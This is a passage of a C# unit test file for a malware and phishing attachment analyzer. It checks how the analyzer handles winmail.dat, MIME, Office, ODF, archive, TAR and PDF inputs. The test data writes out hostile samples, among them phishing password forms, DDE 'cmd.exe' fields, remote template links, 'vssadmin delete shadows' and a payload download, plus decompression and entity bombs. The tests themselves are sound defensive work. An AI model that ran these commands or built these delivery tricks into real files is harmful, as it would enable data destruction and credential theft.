        byte[] html = [.. BitConverter.GetBytes(page.Length + 12), .. BitConverter.GetBytes(page.Length), .. "MELA"u8, 0, 0, 0, 0, .. page];
        var formatted = Analyze("winmail.dat", [0x78, 0x9F, 0x3E, 0x22, 1, 0, .. Attribute(0x00069003, html)]);
        Assert.Equal(("message.html", ThreatVerdict.Suspicious), (Assert.Single(formatted.Attachments!).FileName, formatted.Verdict));

        // An attached message has a name but no content of its own, and a text in front of the real one is a decoy
        byte[] decoy = [.. "LZFu decoy "u8, .. new byte[40]];
        byte[] message = [0x78, 0x9F, 0x3E, 0x22, 1, 0, .. Attribute(0x00069003, decoy), .. Attribute(0x00069002, new byte[14]), .. Attribute(0x00018010, "Offer.msg\0"u8.ToArray())];
        Assert.Equal(ThreatVerdict.Unknown, Analyze("winmail.dat", message).Verdict);

        // Truncated, trailing-garbage, or invalid-level winmail.dat must NEVER look Benign
        byte[] trunc8 = [0x78, 0x9F, 0x3E, 0x22, 1, 0, 1, 0];
        var trunc8Result = Analyze("winmail.dat", trunc8);
        Assert.Equal(ThreatVerdict.Unknown, trunc8Result.Verdict);
        Assert.Contains(trunc8Result.Findings, AnalysisGap.IsIn);

        byte[] trailing = [0x78, 0x9F, 0x3E, 0x22, 1, 0, .. Attribute(0x00089006, [1, 0, 0, 0]), 2, 0x0F, 0x80, 0x06, 0];
        var trailingResult = Analyze("winmail.dat", trailing);
        Assert.Equal(ThreatVerdict.Unknown, trailingResult.Verdict);
        Assert.Contains(trailingResult.Findings, AnalysisGap.IsIn);

        byte[] badLevel = [0x78, 0x9F, 0x3E, 0x22, 1, 0, 9, .. BitConverter.GetBytes(0x00089006u), .. BitConverter.GetBytes(1), 0, 0, 0];
        var badLevelResult = Analyze("winmail.dat", badLevel);
        Assert.Equal(ThreatVerdict.Unknown, badLevelResult.Verdict);
        Assert.Contains(badLevelResult.Findings, AnalysisGap.IsIn);

        // Appending a trailing garbage byte after a malicious attachment MUST STILL scan the attachment (never downgrade Malicious to Unknown)
        byte[] maliciousWithTail = [0x78, 0x9F, 0x3E, 0x22, 1, 0, .. Attribute(0x00069002, new byte[14]), .. Attribute(0x00018010, "run.ps1\0"u8.ToArray()), .. Attribute(0x0006800F, script), 0x00];
        var maliciousTailResult = Analyze("winmail.dat", maliciousWithTail);
        Assert.Equal(ThreatVerdict.Malicious, maliciousTailResult.Verdict);
        Assert.Contains(maliciousTailResult.Attachments!, a => a.FileName == "run.ps1");
        Assert.Contains(maliciousTailResult.Findings, AnalysisGap.IsIn);

        // Truncating ONLY the final 2 checksum bytes after a complete malicious payload MUST STILL scan run.ps1 AND record AnalysisGap
        byte[] maliciousMissingChecksum = [0x78, 0x9F, 0x3E, 0x22, 1, 0, .. Attribute(0x00069002, new byte[14]), .. Attribute(0x00018010, "run.ps1\0"u8.ToArray()), .. Attribute(0x0006800F, script)[..^2]];
        var missingChecksumResult = Analyze("winmail.dat", maliciousMissingChecksum);
        Assert.Equal(ThreatVerdict.Malicious, missingChecksumResult.Verdict);
        Assert.Contains(missingChecksumResult.Attachments!, a => a.FileName == "run.ps1");
        Assert.Contains(missingChecksumResult.Findings, AnalysisGap.IsIn);
    }

    [Fact]
    public void MalformedEmailEncodingsAndDuplicateMultipartEncoding_NeverHideAttachmentsOrLookBenign()
    {
        // 1. Duplicate Content-Transfer-Encoding (7bit + base64) on multipart/mixed MUST still decode the base64 multipart and unpack login.html
        var inner = "--inner\r\nContent-Type: text/html; name=\"login.html\"\r\nContent-Disposition: attachment; filename=\"login.html\"\r\n\r\n<html><body><form action=\"https://evil-steal.invalid/post\"><input type=\"password\" name=\"pw\"></form></body></html>\r\n--inner--\r\n";
        var dupCte = "From: News <news@outside.invalid>\r\nTo: victim@contoso.example\r\nSubject: Weekly digest\r\nMIME-Version: 1.0\r\n" +
                     "Content-Type: multipart/mixed; boundary=\"inner\"\r\nContent-Transfer-Encoding: 7bit\r\nContent-Transfer-Encoding: base64\r\n\r\n" +
                     Convert.ToBase64String(Encoding.ASCII.GetBytes(inner)) + "\r\n";
        var dupResult = Analyze("dup-cte.eml", Encoding.ASCII.GetBytes(dupCte));
        Assert.NotNull(dupResult.Attachments);
        Assert.Contains(dupResult.Attachments!, a => a.FileName == "login.html");
        Assert.True(dupResult.Verdict is ThreatVerdict.Suspicious or ThreatVerdict.Malicious, $"Expected Suspicious/Malicious, got {dupResult.Verdict}");

        // 2. Unrecognized Content-Transfer-Encoding MUST NOT look Benign
        var unkCte = "From: Sender <s@outside.invalid>\r\nTo: victim@contoso.example\r\nSubject: Hello\r\nMIME-Version: 1.0\r\nContent-Type: text/plain\r\nContent-Transfer-Encoding: x-custom-rot13\r\n\r\nUryyb\r\n";
        var unkCteResult = Analyze("unk-cte.eml", Encoding.ASCII.GetBytes(unkCte));
        Assert.Equal(ThreatVerdict.Unknown, unkCteResult.Verdict);
        Assert.Contains(unkCteResult.Findings, AnalysisGap.IsIn);
        Assert.Null(unkCteResult.Email?.Fingerprint);

        // 3. Unrecognized charset MUST NOT look Benign
        var unkCharset = "From: Sender <s@outside.invalid>\r\nTo: victim@contoso.example\r\nSubject: Notice\r\nMIME-Version: 1.0\r\nContent-Type: text/plain; charset=\"x-totally-bogus-999\"\r\n\r\nOrdinary text.\r\n";
        var unkCharsetResult = Analyze("unk-charset.eml", Encoding.ASCII.GetBytes(unkCharset));
        Assert.Equal(ThreatVerdict.Unknown, unkCharsetResult.Verdict);
        Assert.Contains(unkCharsetResult.Findings, AnalysisGap.IsIn);
        Assert.Null(unkCharsetResult.Email?.Fingerprint);

        // 3b. Unrecognized charset on a text/plain ATTACHMENT (skipping AddText) MUST STILL fail closed (never Benign)
        var unkCharsetAtt = "From: Sender <s@outside.invalid>\r\nTo: victim@contoso.example\r\nSubject: Notice\r\nMIME-Version: 1.0\r\n" +
                            "Content-Type: multipart/mixed; boundary=\"b\"\r\n\r\n--b\r\nContent-Type: text/plain\r\n\r\nSee attached.\r\n" +
                            "--b\r\nContent-Type: text/plain; charset=\"x-totally-bogus-999\"\r\nContent-Disposition: attachment; filename=\"note.txt\"\r\n\r\nOrdinary text.\r\n--b--\r\n";
        var unkCharsetAttResult = Analyze("unk-charset-att.eml", Encoding.ASCII.GetBytes(unkCharsetAtt));
        Assert.Equal(ThreatVerdict.Unknown, unkCharsetAttResult.Verdict);
        Assert.Contains(unkCharsetAttResult.Findings, AnalysisGap.IsIn);
        Assert.Null(unkCharsetAttResult.Email?.Fingerprint);

        // 3c. Unrecognized charset in Outlook transport headers propagates through ReadHeaderText
        _ = EmailParser.ReadHeaderText("Subject: =?x-totally-bogus-999?Q?Notice?=\r\n", out var outlookUnrecognized);
        Assert.True(outlookUnrecognized);

        // 4. Legitimate international email charset aliases (utf_8, cp1251, win-1252, x-mac-roman, x-windows-949) stay recognized (no false Unknown)
        foreach (var charset in new[] { "utf_8", "cp1251", "win-1252", "x-mac-roman", "x-windows-949" })
        {
            var legit = $"From: Sender <s@outside.invalid>\r\nTo: victim@contoso.example\r\nSubject: Hello\r\nMIME-Version: 1.0\r\nContent-Type: text/plain; charset=\"{charset}\"\r\n\r\nOrdinary note.\r\n";
            var legitResult = Analyze("legit-cs.eml", Encoding.ASCII.GetBytes(legit));
            Assert.Equal(ThreatVerdict.Benign, legitResult.Verdict);
        }

        // 5. Base64 split after '=' with a digit-only second chunk decodes both chunks cleanly (without merging into "Hi4")
        var digitChunk = Convert.ToBase64String("Hi"u8) + "\r\n" + Convert.ToBase64String([0xD3, 0x5E, 0xB6]); // "SGk=\r\n0162"
        var b64Split = "From: Sender <s@outside.invalid>\r\nTo: victim@contoso.example\r\nSubject: Split\r\nMIME-Version: 1.0\r\nContent-Type: text/plain; charset=\"iso-8859-1\"\r\nContent-Transfer-Encoding: base64\r\n\r\n" + digitChunk + "\r\n";
        var parsed = EmailParser.Parse(Encoding.ASCII.GetBytes(b64Split));
        Assert.Contains("Hi\u00D3^\u00B6", parsed.PlainText, StringComparison.Ordinal);
        Assert.DoesNotContain("Hi4", parsed.PlainText, StringComparison.Ordinal);
    }

    public static TheoryData<string, byte[], string> Tricks => new()
    {
        { "invoice.docm", Office(("word/vbaProject.bin", Noise(2000))), "NL-YARA-014" },
        { "budget.xlsm", Office(("xl/macrosheets/sheet1.xml", "x"u8.ToArray())), "NL-YARA-014" },
        { "old.doc", [0xD0, 0xCF, 0x11, 0xE0, .. new byte[60], .. Encoding.Unicode.GetBytes("_VBA_PROJECT_CUR")], "NL-YARA-014" },
        { "quote.docx", Office(("word/_rels/settings.xml.rels", Relationship(TemplateType, "https://template-host.sbs/a.dotm"))), "NL-YARA-016" },
        { "thesis.doc", [0xD0, 0xCF, 0x11, 0xE0, .. Noise(500), .. "\0Equation.3\0"u8], "NL-YARA-015" },
        { "scan.zip", Zip(("scan_0412.pdf.js", "x"u8.ToArray())), "NL-YARA-017" },
        { "docs.zip", Zip(("folder/Contract.LNK", "x"u8.ToArray())), "NL-YARA-017" },
        { "setup.zip", Zip(("setup.exe", Noise(3000))), "NL-YARA-018" },
        { "secret.zip", Encrypted(Zip(("statement.pdf", Noise(3000)))), "NL-YARA-019" },
        { "dde.docx", Office(("word/a.xml", Word("<w:r><w:instrText> dde</w:instrText></w:r><w:r><w:instrText>auto cmd.exe \"/k calc\"</w:instrText></w:r>"))), "NL-YARA-020" },
        { "nested.docx", Office(("word/a.xml", Word("<w:r><w:instrText>IF 1 = </w:instrText><w:fldChar w:fldCharType='begin'/><w:instrText>DDE excel x</w:instrText></w:r>"))), "NL-YARA-020" },
        { "dde.xlsx", Office(("xl/externalLinks/externalLink1.xml", "<externalLink><ddeLink ddeService=\"cmd\" ddeTopic=\"/c calc\"/></externalLink>"u8.ToArray())), "NL-YARA-020" },
        { "picture.js", [.. "GIF89a = 1; new ActiveXObject('WScript.Shell').Run('calc')"u8], "NL-YARA-003" },
        { "form.pdf", [.. "%PDF-1.7\n1 0 obj << /S /JavaScript /JS (app.alert(1)) >>"u8], "NL-YARA-013" }
    };

    [Theory]
    [MemberData(nameof(Tricks))]
    public void DeliveryTrick_IsFoundAndMappedToAttack(string name, byte[] content, string rule)
    {
        var result = Analyze(name, content);

        Assert.True(result.MatchedRules.Any(r => r.RuleId == rule), string.Join(" | ", result.Findings));
        Assert.NotEmpty(AttackTechniqueMapper.Map([], [result]));
    }

    [Theory]
    [InlineData(0)]
    [InlineData(1)]
    public void Utf16Strings_AreFoundAtAnyOffset(int offset)
    {
        byte[] program = [(byte)'M', (byte)'Z', .. new byte[100 + offset], .. Encoding.Unicode.GetBytes("vssadmin delete shadows /all"), 1, 1];

        Assert.Contains(Analyze("tool.exe", program).MatchedRules, r => r.RuleId == "NL-YARA-006");
    }

    [Theory]
    [InlineData("a.js", "s.Run('x'); el.id = foo.name; $x.click(); fetch('https://evil.sbs/a'); var h = \"cdn.evil.top\"; go(`c2.evil.xyz`)", "cdn.evil.top c2.evil.xyz evil.sbs")]
    [InlineData("a.ps1", "$c = New-Object System.Net.WebClient; $c.name; iwr drop.evil.sbs/p.exe; [Net.Sockets]; tcp evil.top:4444", "drop.evil.sbs evil.top")]
    [InlineData("a.html", "<html><p>evil.sbs</p><script>document.body.id; window.location.link</script></html>", "evil.sbs")]
    [InlineData("hosts.txt", "blocked: evil.sbs and s.run", "evil.sbs s.run")]
    public void NamesInProgramCode_AreNotMistakenForDomains(string file, string text, string expected)
    {
        var domains = Analyze(file, Encoding.UTF8.GetBytes(text)).CarvedIocs.Where(i => i.Type == IocType.Domain).Select(i => i.Value);

        Assert.Equal(expected.Split(' ').Order(), domains.Order());
    }

    [Fact]
    public void PaddingDoesNotHideAPayload_AndLargeFilesStayFast()
    {
        var ascii = Encoding.ASCII.GetBytes(string.Concat(Enumerable.Repeat("harmless text \n", 400_000)));
        byte[] script = [.. ascii[..2_000_000], .. "\nvssadmin delete shadows /all"u8];
        Assert.Contains(Analyze("padded.bat", script).MatchedRules, r => r.RuleId == "NL-YARA-006");

        var elapsed = TimeLimit.Start();
        Analyze("largest.bin", [.. Enumerable.Repeat(ascii, 5).SelectMany(a => a).Take(25_000_000)]);
        TimeLimit.Check(elapsed, seconds: 5);

        byte[] program =
        [
            (byte)'M', (byte)'Z', .. Encoding.Unicode.GetBytes("AmsiScanBuffer"), 1, 1, .. ascii, 0,
            .. "powershell -EncodedCommand AAAA https://late-payload.sbs/x"u8
        ];

        var result = Analyze("large.exe", program);

        Assert.Contains(result.MatchedRules, r => r.RuleId == "NL-YARA-011");
        Assert.Contains(result.MatchedRules, r => r.RuleId == "NL-YARA-001");
        Assert.Contains(result.CarvedIocs, i => i.Value == "https://late-payload.sbs/x");
    }

    [Fact]
    public void LinksInsideOfficeDocuments_BecomeIndicators()
    {
        var result = Analyze("lure.docx", Office(("word/_rels/document.xml.rels", Relationship(HyperlinkType, "https://sign-in.example.net/m365"))));

        Assert.Contains(result.CarvedIocs, i => i.Type == IocType.Url && i.Value == "https://sign-in.example.net/m365");
    }

    public static TheoryData<string, byte[]> LinksInDocumentBodies => new()
    {
        { "word/document2.xml", Word("<w:r><w:fldChar w:fldCharType='begin'/></w:r><w:r><w:instrText>HYPER</w:instrText></w:r><w:r><w:instrText>LINK \"https://sign-in.example.net/m365?a=1&amp;b=2\"</w:instrText></w:r><w:r><w:fldChar w:fldCharType='end'/></w:r>") },
        { "word/header1.xml", Word("<w:fldSimple w:instr=' HYPERLINK &quot;https://sign-in.example.net/m365?a=1&amp;b=2&quot; '/>") },
        { "word/footnotes.xml", Word("<w:r><w:t>Copy https://sign-in.</w:t></w:r><w:r><w:t>example.net/m365?a=1&amp;b=2 to your browser</w:t></w:r>") },
        { "xl/worksheets/sheet1.xml", "<worksheet><c><f>HYPERLINK(&quot;https://sign-in.example.net/m365?a=1&amp;b=2&quot;,&quot;Open&quot;)</f><v>Open</v></c></worksheet>"u8.ToArray() },
        { "xl/worksheets/sheet2.xml", "<worksheet><c><f>HYPERLINK(&quot;https://sign-&quot; &amp; &quot;in.example.net/m365?a=1&amp;b=2&quot;,&quot;Open&quot;)</f><v>Open</v></c></worksheet>"u8.ToArray() },
        { "xl/worksheets/sheet3.xml", "<worksheet><c><f>HYPERLINK(_xlfn.CONCAT(&quot;https://sign-&quot;, &quot;in.example&quot;,&quot;.net/m365?a=1&amp;b=2&quot;),&quot;Open&quot;)</f><v>Open</v></c></worksheet>"u8.ToArray() },
        { "xl/connections.xml", "<connections><connection><webPr url='https://sign-in.example.net/m365?a=1&amp;b=2'/></connection></connections>"u8.ToArray() }
    };

    [Theory]
    [MemberData(nameof(LinksInDocumentBodies))]
    public void LinksInTheBodyOfOfficeDocuments_BecomeIndicators(string part, byte[] content)
    {
        var result = Analyze("lure.docx", Office((part, content)));

        Assert.Contains(result.CarvedIocs, i => i.Type == IocType.Url && i.Value == "https://sign-in.example.net/m365?a=1&b=2");
        Assert.DoesNotContain(result.CarvedIocs, i => i.Value.Contains("openxmlformats", StringComparison.Ordinal));
        Assert.DoesNotContain(result.Findings, f => f.Contains("may have been missed"));
    }

    [Fact]
    public void OpenDocumentLinks_BecomeIndicators()
    {
        var body = "<office xmlns:xlink=\"http://www.w3.org/1999/xlink\"><a xlink:href=\"https://sign-in.example.net/odf\">Open</a></office>"u8.ToArray();

        Assert.Contains(Analyze("a.odt", Zip(("content.xml", body))).CarvedIocs, i => i.Value == "https://sign-in.example.net/odf");
    }

    /// <summary>The cell only shows a word. LibreOffice opens the address in its formula.</summary>
    [Theory]
    [InlineData("of:=HYPERLINK(&quot;https://sign-in.example.net/odf&quot;;&quot;Open&quot;)")]
    [InlineData("of:=HYPERLINK(&quot;https://sign-&quot;&amp;&quot;in.example.net/odf&quot;;&quot;Open&quot;)")]
    [InlineData("of:=HYPERLINK(CONCATENATE(&quot;https://&quot;;&quot;sign-in.example.net/odf&quot;);&quot;Open&quot;)")]
    [InlineData("of:=COM.MICROSOFT.WEBSERVICE(&quot;https://sign-in.example.net/odf&quot;)")]
    [InlineData("of:=[&apos;https://sign-in.example.net/odf&apos;#$Sheet1.A1]")]
    public void OpenDocumentFormulas_BecomeIndicators(string formula)
    {
        var body = Encoding.UTF8.GetBytes($"<office xmlns:table=\"t\" xmlns:text=\"x\"><table:table-cell table:formula=\"{formula}\"><text:p>Open</text:p></table:table-cell></office>");

        Assert.Contains(Analyze("a.ods", Zip(("content.xml", body))).CarvedIocs, i => i.Type == IocType.Url && i.Value == "https://sign-in.example.net/odf");
    }

    [Theory]
    [InlineData("HYPERLINK(&quot;https://sign-&quot;&amp;A1,&quot;Open&quot;)", ThreatVerdict.Unknown)]
    [InlineData("HYPERLINK(&quot;https://garden.example.org/item/&quot;&amp;A1,&quot;Open&quot;)", ThreatVerdict.Benign)]
    public void FormulaThatTakesTheSiteFromACell_IsNoAllClear(string formula, ThreatVerdict verdict)
    {
        var sheet = Encoding.UTF8.GetBytes($"<worksheet><c><f>{formula}</f><v>Open</v></c></worksheet>");
        var result = Analyze("a.xlsx", Office(("xl/worksheets/sheet1.xml", sheet)));

        Assert.Equal(verdict, result.Verdict);
        Assert.DoesNotContain(result.CarvedIocs, i => i.Value.Contains("sign-", StringComparison.Ordinal));
    }

    [Fact]
    public void DocumentThatIsTooLong_SaysSoAndKeepsWhatWasFound()
    {
        var link = Word("<w:r><w:t>https://sign-in.example.net/first</w:t></w:r>");
        var padding = Encoding.ASCII.GetBytes($"<w>{new string(' ', 20_000_000)}</w>");

        var result = Analyze("a.docx", Office(("word/a.xml", link), ("word/b.xml", padding)));

        Assert.Contains(result.CarvedIocs, i => i.Value == "https://sign-in.example.net/first");
        Assert.Contains(result.Findings, f => f.Contains("may have been missed"));
    }

    [Fact]
    public void FilesInArchives_AreAnalysedLikeAttachments()
    {
        var page = "<html><title>PayPal login</title><form action='https://collect.sign-in.example.net/p'><input type=password></form></html>"u8.ToArray();
        var zip = Zip(("logo.png", [0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, .. Noise(500)]), ("docs/Invoice.html", page));

        foreach (var (name, content) in new (string, byte[])[]
                 {
                     ("a.zip", zip), ("a.zip", Zip(("inner.zip", zip))), ("a.html.gz", Gzip(page)), ("a.tgz", Gzip(Tar("Invoice.html", page))),
                     ("a.docx", Office(("word/embeddings/Invoice.html", page))), ("a.docx", Office(("word/Invoice.html", page)))
                 })
        {
            var result = Analyze(name, content);
            var file = result.WithAttachments().Single(r => r.FileName is "Invoice.html" or "a.html");

            Assert.Equal((ThreatVerdict.Malicious, ThreatVerdict.Malicious), (file.Verdict, result.Verdict));
            Assert.Equal(Convert.ToHexStringLower(System.Security.Cryptography.SHA256.HashData(page)), file.Sha256);
            Assert.NotNull(file.ContainedIn);
            Assert.DoesNotContain(AttackTechniqueMapper.Map([], [.. result.WithAttachments()]), t => t.Id == "T1566.001");
            Assert.Contains(result.CarvedIocs, i => i.Value == "https://collect.sign-in.example.net/p");
        }
    }

    [Fact]
    public void DamagedOrProtectedFiles_DoNotHideTheOthers_AndAreMentioned()
    {
        var page = "<html><title>PayPal login</title><form action='https://collect.sign-in.example.net/p'><input type=password></form></html>"u8.ToArray();

        // An unknown compression method in the first file, a wrong checksum, and a second archive behind the end of the first
        var zip = Zip(("first.txt", Noise(300)), ("Invoice.html", page));
        zip[8] = 95;
        zip[Encoding.Latin1.GetString(zip).IndexOf("PK\u0001\u0002", StringComparison.Ordinal) + 10] = 95;
        var gzip = Gzip(page);
        gzip[^6] ^= 0xFF;
        foreach (var (name, content) in new[] { ("a.zip", zip), ("a.html.gz", gzip) })
        {
            var result = Analyze(name, content);
            Assert.Equal(ThreatVerdict.Malicious, result.Verdict);
            Assert.Contains(result.Findings, f => f.Contains("could not be read completely") && AnalysisGap.IsIn(f));
        }

        Assert.Equal(ThreatVerdict.Unknown, Analyze("a.zip", Encrypted(Zip(("notes.txt", Noise(300))))).Verdict);
        Assert.Equal(ThreatVerdict.Unknown, Analyze("a.tar", Tar("notes.txt", "hello"u8.ToArray())[..700]).Verdict);
    }

    [Fact]
    public void TarFile_IsRecognisedByItsChecksum_AndItsNamesCount()
    {
        var shortcut = Tar("Contract.lnk", Noise(300));
        Assert.Contains(Analyze("a.tar", shortcut).MatchedRules, r => r.RuleId == "NL-YARA-017");

        // An old format without a signature, whose first file has the name of a picture
        var old = Tar("GIF89a.html", "<html><title>PayPal login</title><form action='https://collect.sign-in.example.net/p'><input type=password></form></html>"u8.ToArray());
        old.AsSpan(257, 8).Clear();
        "        "u8.CopyTo(old.AsSpan(148));
        Encoding.ASCII.GetBytes($"{Convert.ToString(old.Take(512).Sum(b => b), 8).PadLeft(6, '0')}\0 ").CopyTo(old, 148);
        Assert.Equal(("TAR Archive", ThreatVerdict.Malicious), (Analyze("a.bin", old).DetectedFileType, Analyze("a.bin", old).Verdict));

        // A header that claims two gigabytes
        "17777777777"u8.CopyTo(old.AsSpan(124));
        "        "u8.CopyTo(old.AsSpan(148));
        Encoding.ASCII.GetBytes($"{Convert.ToString(old.Take(512).Sum(b => b), 8).PadLeft(6, '0')}\0 ").CopyTo(old, 148);
        Assert.Equal(ThreatVerdict.Unknown, Analyze("a.bin", old).Verdict);
    }

    [Fact]
    public void OfficeDocuments_CannotHideAnythingBehindPaddingOrNames()
    {
        const string template = "https://template-host.sbs/a.dotm";
        var padded = Encoding.UTF8.GetBytes(new string(' ', 400_000) + Encoding.UTF8.GetString(Relationship(TemplateType, template)));
        var many = Enumerable.Range(0, 60).Select(i => ($"word/_rels/p{i}.xml.rels", "<Relationships/>"u8.ToArray())).Append(("word/_rels/settings.xml.rels", Relationship(TemplateType, template))).ToArray();
        Assert.All([Office(("word/_rels/settings.xml.rels", padded)), Office(many)], file => Assert.Contains(Analyze("a.docx", file).MatchedRules, r => r.RuleId == "NL-YARA-016"));

        byte[] ole = [0xD0, 0xCF, 0x11, 0xE0, .. new byte[60], .. "cmd.exe /c vssadmin delete shadows /all /quiet"u8];
        Assert.All(["word/media/image1.png", "word/media/oleObject1.bin"], name =>
            Assert.Contains(Analyze("a.docx", Office((name, ole))).WithAttachments(), r => r.FileName == Path.GetFileName(name) && r.Verdict != ThreatVerdict.Benign));

        var withDocumentType = "<!DOCTYPE a><office xmlns:xlink=\"http://www.w3.org/1999/xlink\"><a xlink:href=\"https://sign-in.example.net/odf\">Open</a></office>"u8.ToArray();
        Assert.Contains(Analyze("a.odt", Zip(("content.xml", withDocumentType))).CarvedIocs, i => i.Value == "https://sign-in.example.net/odf");
        Assert.Equal(ThreatVerdict.Unknown, Analyze("a.odt", Zip(("content.xml", "<a><b>"u8.ToArray()))).Verdict);
    }

    [Fact]
    public void OrdinaryDocuments_AreReadCorrectly()
    {
        var text = Analyze("a.docx", Office(("word/a.xml", Word("<w:r><w:t>https://contoso.com/help</w:t><w:br/><w:t>Regards</w:t></w:r>"))));
        Assert.Contains(text.CarvedIocs, i => i.Value == "https://contoso.com/help");

        // DDE is also the name of a column and of a sheet
        Assert.Empty(Analyze("a.xlsx", Office(("xl/worksheets/sheet1.xml", "<worksheet><c><f>DDE!A1*2</f></c></worksheet>"u8.ToArray()))).MatchedRules);
    }

    [Fact]
    public void LargeArchive_ListsTheRiskiestFilesFirst_AndSaysWhatWasLeftOut()
    {
        var files = Enumerable.Range(0, 530).Select(i => ($"notes{i}.txt", "Meeting at ten."u8.ToArray())).ToArray();
        files[60] = ("run.ps1", "vssadmin delete shadows /all /quiet"u8.ToArray());

        var result = Analyze("a.zip", Zip(files));

        Assert.Equal(("run.ps1", 10), (result.Attachments![0].FileName, result.Attachments.Count));
        Assert.Contains(result.Findings, f => f.StartsWith("30 files in a.zip went beyond the limits") && f.Contains("may have been missed"));
    }

    [Fact]
    public void ThousandsOfIndicators_AreLimited_WithoutLosingTheAddress()
    {
        static string Hashes(int file) => string.Join('\n', Enumerable.Range(0, 5000).Select(i => $"{file:x8}{i:x56}"));
        var files = Enumerable.Range(0, 12).Select(i => ($"{i}.txt", Encoding.ASCII.GetBytes($"{Hashes(i)}\nhttps://real{i}.sign-in.example.net/p"))).ToArray();

        var single = Analyze("a.txt", files[0].Item2);
        Assert.Equal(IndicatorLimits.MaxPerType, single.CarvedIocs.Count(i => i.Type == IocType.Sha256));
        Assert.Contains(single.CarvedIocs, i => i.Value == "https://real0.sign-in.example.net/p");
        Assert.Equal(ThreatVerdict.Unknown, single.Verdict);
        Assert.Contains(single.Findings, f => f.Contains("more indicators than are kept"));

        var archive = Analyze("a.zip", Zip(files));
        Assert.Equal(IndicatorLimits.MaxPerType, archive.CarvedIocs.Count(i => i.Type == IocType.Sha256));
        Assert.InRange(archive.WithAttachments().Skip(1).Sum(a => a.CarvedIocs.Count), 1, IndicatorLimits.MaxPerUpload);
        Assert.Contains(archive.CarvedIocs, i => i.Value == "https://real0.sign-in.example.net/p");
    }

    [Fact]
    public void HostileArchives_AreHandledQuickly()
    {
        // 200 MB of zeros in a relationship file, a file that ends early, and an XML entity bomb
        var bomb = Office(("word/_rels/a.rels", new byte[200_000_000]));
        var truncated = Zip(("a.txt", Noise(5000)))[..3000];
        var documentBomb = Office(("word/a.xml", new byte[200_000_000]), ("word/b.xml", Encoding.ASCII.GetBytes(string.Concat(Enumerable.Repeat("<a b='://'>", 1_000_000)))));
        var fileBombs = Zip(Enumerable.Range(0, 200).Select(i => ($"{i}.txt", new byte[1_000_000])).ToArray());
        var nested = fileBombs;
        for (var i = 0; i < 5; i++)
        {
            nested = Zip(("a.zip", nested), ("b.zip", nested), ("c.zip", nested));
        }

        // Small files that expand while they are decoded, not while they are unpacked
        var deep = Office(("word/a.xml", Encoding.ASCII.GetBytes(string.Concat(Enumerable.Repeat("<a>", 4_000_000)))));
        var objects = new MemoryStream();
        using (var zlib = new ZLibStream(objects, CompressionLevel.Fastest, leaveOpen: true))
        {
            zlib.Write(Encoding.ASCII.GetBytes(string.Concat(Enumerable.Repeat("a.co ", 800_000))));
        }

        byte[] repeated = [.. "%PDF-1.7\n"u8, .. Enumerable.Repeat<byte[]>([.. "1 0 obj <</Type/ObjStm/Filter/FlateDecode>>\nstream\n"u8, .. objects.ToArray(), .. "\nendstream\n"u8], 10).SelectMany(b => b)];
        var pdfs = Zip(Enumerable.Range(0, 90).Select(i => ($"{i}.pdf", repeated)).ToArray());

        var entities = Office(("word/_rels/b.rels", "<!DOCTYPE r [<!ENTITY a \"aaaa\"><!ENTITY b \"&a;&a;&a;\">]><Relationships>&b;</Relationships>"u8.ToArray()));
        var elapsed = TimeLimit.Start();

        foreach (var content in new[] { bomb, documentBomb, truncated, entities, fileBombs, nested, Gzip(new byte[200_000_000]), deep, repeated, pdfs })
        {
            Assert.NotEqual(ThreatVerdict.Malicious, Analyze("a.docx", content).Verdict);
        }

        TimeLimit.Check(elapsed, seconds: 40);
    }

    private static StaticArtifactAnalysisResult Analyze(string name, byte[] content) => new StaticArtifactAnalyzer(new IocExtractor()).Analyze(name, content);

    private static byte[] Noise(int length)
    {
        var bytes = new byte[length];
        new Random(7).NextBytes(bytes);
        return bytes;
    }

    private static byte[] Relationship(string type, string target) => Encoding.UTF8.GetBytes(
        $"""<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="{type}" Target="{target}" TargetMode="External"/></Relationships>""");

    private static byte[] Word(string content) => Encoding.UTF8.GetBytes(
        $"<w:document xmlns:w=\"http://schemas.openxmlformats.org/wordprocessingml/2006/main\"><w:body><w:p>{content}</w:p></w:body></w:document>");

    private static byte[] Gzip(byte[] content)
    {
        using var output = new MemoryStream();
        using (var gzip = new GZipStream(output, CompressionLevel.Fastest))
        {
            gzip.Write(content);
        }

        return output.ToArray();
    }

    private static byte[] Tar(string name, byte[] content)
    {
        using var output = new MemoryStream();
        using (var tar = new System.Formats.Tar.TarWriter(output, leaveOpen: true))
        {
            tar.WriteEntry(new System.Formats.Tar.PaxTarEntry(System.Formats.Tar.TarEntryType.RegularFile, name) { DataStream = new MemoryStream(content) });
        }

        return output.ToArray();
    }

    /// <summary>An image with one directory, and names as Windows writes them (Joliet).</summary>
    private static byte[] Iso(params (string Name, byte[] Content)[] files)
    {
        const int sector = 2048;
        const int directory = 18;
        static byte[] Both(int value) => [.. BitConverter.GetBytes(value), .. BitConverter.GetBytes(System.Buffers.Binary.BinaryPrimitives.ReverseEndianness(value))];
        static byte[] Record(int extent, int length, bool isDirectory, byte[] name)
        {
            var size = 33 + name.Length + (name.Length % 2 == 0 ? 1 : 0);
            byte[] record = [(byte)size, 0, .. Both(extent), .. Both(length), .. new byte[7], (byte)(isDirectory ? 2 : 0), 0, 0, 1, 0, 0, 1, (byte)name.Length, .. name];
            return [.. record, .. new byte[size - record.Length]];
        }

        var image = new List<byte>(new byte[16 * sector]);
        void Pad() => image.AddRange(new byte[(sector - image.Count % sector) % sector]);
        var root = Record(directory, sector, isDirectory: true, [0]);
        byte[] descriptor = [2, .. "CD001"u8, 1, .. new byte[81], .. "%/E"u8, .. new byte[65], .. root];
        image.AddRange(descriptor);
        Pad();
        image.AddRange([0xFF, .. "CD001"u8, 1]);
        Pad();

        var next = directory + 1;
        image.AddRange([.. root, .. Record(directory, sector, isDirectory: true, [1])]);
        foreach (var (name, content) in files)
        {
            image.AddRange(Record(next, content.Length, isDirectory: false, Encoding.BigEndianUnicode.GetBytes($"{name};1")));
            next += (content.Length + sector - 1) / sector;
        }

        // A folder that leads back to the beginning
        image.AddRange(Record(directory, sector, isDirectory: true, Encoding.BigEndianUnicode.GetBytes("loop")));
        Pad();
        foreach (var (_, content) in files)
        {
            image.AddRange(content);
            Pad();
        }

        return [.. image];
    }

    private static byte[] Office(params (string Name, byte[] Content)[] parts) =>
        Zip([("[Content_Types].xml", "<Types/>"u8.ToArray()), ("word/document.xml", "<w/>"u8.ToArray()), .. parts]);

